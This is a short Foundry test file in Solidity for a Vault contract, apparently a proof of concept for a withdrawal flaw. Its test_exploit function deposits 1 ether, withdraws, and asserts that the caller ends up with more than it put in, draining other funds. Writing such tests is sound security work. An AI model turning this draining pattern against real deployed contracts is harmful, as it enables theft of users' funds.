// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import "../src/Vault.sol";
contract Dry is Test {
  Vault v; address a = address(0xA11CE);
  function setUp() public { v = new Vault(address(0)); vm.deal(a, 2 ether); vm.deal(address(v), 10 ether); }
  function test_sanity() public { vm.prank(a); v.deposit{value: 1 ether}(); assertEq(v.bal(a), 1 ether); }
  function test_exploit() public { vm.startPrank(a); v.deposit{value: 1 ether}(); v.withdraw(); vm.stopPrank(); assertGt(a.balance, 2 ether); }
}
